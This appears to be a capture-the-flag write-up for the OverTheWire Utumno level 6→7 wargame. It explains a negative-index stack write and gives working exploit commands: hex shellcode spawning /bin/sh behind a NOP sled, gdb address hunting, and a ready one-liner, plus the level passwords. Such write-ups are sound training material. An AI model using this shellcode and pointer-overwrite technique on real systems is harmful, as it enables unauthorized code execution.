---
title: "OverTheWire Utumno — Level 6 → 7"
description: "A step by step tutorial for OverTheWire Utumno Level 6 → 7."
pubDate: "2025-01-29"
slug: "overTheWire-Utumno-Level-6-to-7"
category: "Reverse Engineering"
series: "utumno"
seriesOrder: 7
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "pwn", "memory-corruption", "got-overwrite", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/utumno/utumno7.html"
comments: true
readingTime: 5
---

## Login

Use the password from **Level 5 → 6**:

```bash
ssh utumno6@utumno.labs.overthewire.org -p 2227
# password: eiluquieth
```

Then move to the game folder:

```bash
cd /utumno
```

---

## Task

Binary: **`/utumno/utumno6`**

* Requires **three arguments**:

  1. **index** (base-10),
  2. **value** (base-16),
  3. **description** (string).
* It stores `value` into a **stack table** at `table[index]`, copies the description into a heap buffer, then prints:

```
Table position <index> has value <value>
Description: <desc>
```

**Goal:** Abuse indexing with **`index = -1`** so the program treats the **second argument as a pointer**, then make that pointer reference our **third argument**, which we fill with an address into an **env-based NOP sled + shellcode**. Return lands in the sled → gets a shell.

---

## Under the Hood: Signed vs. Unsigned Array Bounds

The root cause in `utumno6` is a classic **missing lower-bound check on a signed comparison**:

```text
  Stack layout inside main():
    [ ebp - 0x34 ]  char *ptr       ◀── table[-1] writes RIGHT HERE!
    [ ebp - 0x30 ]  uint table[10]  (indices 0 .. 9)
    [ ebp - 0x04 ]  saved frame bookkeeping
    [ ebp + 0x00 ]  saved EBP
    [ ebp + 0x04 ]  saved EIP
```

* **`jle` vs `jbe` in x86 assembly:** `strtoul()` parses `"-1"` as `0xffffffff`. When the compiled check executes `cmp idx, 0xA; jle within`, the signed jump (`jle`, jump if less-or-equal in two's complement) treats `0xffffffff` as `-1 <= 10` and lets it pass straight through! Had the compiler checked an unsigned type (`size_t`), it would have emitted `jbe` (jump if below-or-equal unsigned), immediately rejecting `0xffffffff > 10`.
* **Pointer redirection via negative indexing:** Because the heap pointer `ptr = malloc(0x20)` sits immediately below `table[0]` at `[ebp - 0x34]`, writing to `table[-1]` overwrites `ptr` with `argv[2]`, turning the subsequent `strcpy(ptr, argv[3])` into a controlled write to whichever address `argv[2]` holds.
* **Defensive engineering note:** Always declare array indices as unsigned `size_t` (or validate both `idx >= 0 && idx < ARRAY_LEN`), enable `-Wsign-compare` / `-Werror` in CI, and compile with Full RELRO, stack canaries, NX, and ASLR so an out-of-bounds write cannot easily redirect control flow.

---

## Source Code (Disassembly Excerpt)

Key parts from `main`:

```asm
cmp  [ebp+0x8], 0x2         ; need ≥ 3 args
jg   ok
puts("Missing args"); exit(1)

ok:
ptr = malloc(0x20)          ; heap buffer for description
...
val = strtoul(argv[2], 0, 16) ; base-16 "value"
idx = strtoul(argv[1], 0, 10) ; base-10 "index"
cmp  idx, 0xA               ; if idx > 10 → exit
jle  within
puts("Out of bounds"); exit(1)

within:
[ebp + idx*4 - 0x30] = val  ; write into stack table
strcpy(ptr, argv[3])        ; store description on heap (not directly vuln)
printf("Table position %u has value %u\nDescription: %s\n", idx, table[idx], ptr)
```

**Observation:** With `idx = -1` (i.e., `0xFFFFFFFF`), the write turns into:

```
[ebp - 0x34] = val
```

Later behavior lets **`val` be dereferenced/used** such that it can influence control flow. Practically, you can set `val` to a **stack address** that **points to your 3rd argument**, and place your **desired 4-byte RET** there.

---

## Exploitation Steps

### 1) Recon behavior

```bash
./utumno6
# Missing args
./utumno6 1 2
# Segmentation fault
./utumno6 1 2 3
# Table position 1 has value 2
# Description: 3
```

### 2) Prove pointer control with `index = -1`

Outside gdb:

```bash
strace ./utumno6 -1 0x41414141 foobar
# ... SIGSEGV si_addr=0x41414141
```

Inside gdb you may see libc faults instead; so grab a **valid stack address** (e.g., from `$esp`) and use that as `value`:

```gdb
(gdb) run -1 0x41414141 BBBB
# SIGSEGV in libc

(gdb) x/16x $esp
# e.g., 0xffffd628 appears on stack

(gdb) run -1 0xffffd628 BBBB
# SIGSEGV at 0x42424242  → EIP == 'BBBB'
```

This shows **`argv[2]` used as a pointer to `argv[3]`**, and the 4 bytes in `argv[3]` become the **return address**.

---

### 3) Stage env shellcode and locate it

Export **EGG** with a long **NOP sled** + `/bin//sh` shellcode:

```bash
export EGG=$(python -c "print 300*'\x90' + '\x31\xc9\xf7\xe1\xb0\x0b\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80'")
```

Crash once to read a stable `$esp`, then scan memory to find EGG:

```gdb
(gdb) run -1 0xffffffff $(python -c "print 'BBBB'")
# crash…
(gdb) info reg esp
# esp = 0xffffd4e8  (example)

(gdb) x/2048x $esp
# ... You'll see the EGG env with many 0x90 and your shellcode bytes ...
# e.g., sled around 0xffffddcc
```

### 4) Aim the pointer to your third arg & place sled address there

Now set:

* **`argv[2]`** = address of **your current stack frame** (so it points to **`argv[3]`**),
* **`argv[3]`** = **little-endian address** somewhere **inside the NOP sled** (e.g., `0xffffddcc → "\xcc\xdd\xff\xff"`).

In gdb:

```gdb
(gdb) run -1 0xffffd4e8 $(python -c "print '\xcc\xdd\xff\xff'")
# process executes /bin/dash  → shell spawned
```

Outside gdb, stack layout shifts; add a small **+offset** to the second arg until it hits (increments of \~0x10–0x20 work well):

```bash
./utumno6 -1 0xffffd518 $(python -c "print '\xcc\xdd\xff\xff'")
$ whoami
utumno7
$ cat /etc/utumno_pass/utumno7
totiquegae
```

---

## Password

From my run:

```
totiquegae
```

---

## Quick One-liner

```bash
export EGG=$(python - <<'PY'
print 300*'\x90' + '\x31\xc9\xf7\xe1\xb0\x0b\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80'
PY
)
# Try a few nearby stack pointers for argv[2]; argv[3] = sled address (LE)
./utumno6 -1 0xffffd518 $(python -c "print '\xcc\xdd\xff\xff'") && whoami && cat /etc/utumno_pass/utumno7
```

---

## Troubleshooting

* **Still “Missing args”?** Provide all three: `<index> <value> <desc>`.
* **Pointer trick not working in gdb?** Use a **valid stack address** (e.g., current `$esp`) for `argv[2]`. Outside gdb, adjust it upward/downward by small steps.
* **No sled found?** Re-export `EGG` with a longer NOP sled and rescan memory (`x/2048x $esp`).
* **Crash at libc instead of EIP control?** That’s normal in gdb—use the **stack address approach** to point `argv[2]` at `argv[3]`.
* **Endianness gotcha:** The 3rd arg must be **little-endian** bytes of your sled address.

---

**Congrats 🎉** You turned a **negative index** into a **write-what-where pointer trick**, then jumped into an **env-based sled** for clean code execution. Onward to **Level 7 → 8**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

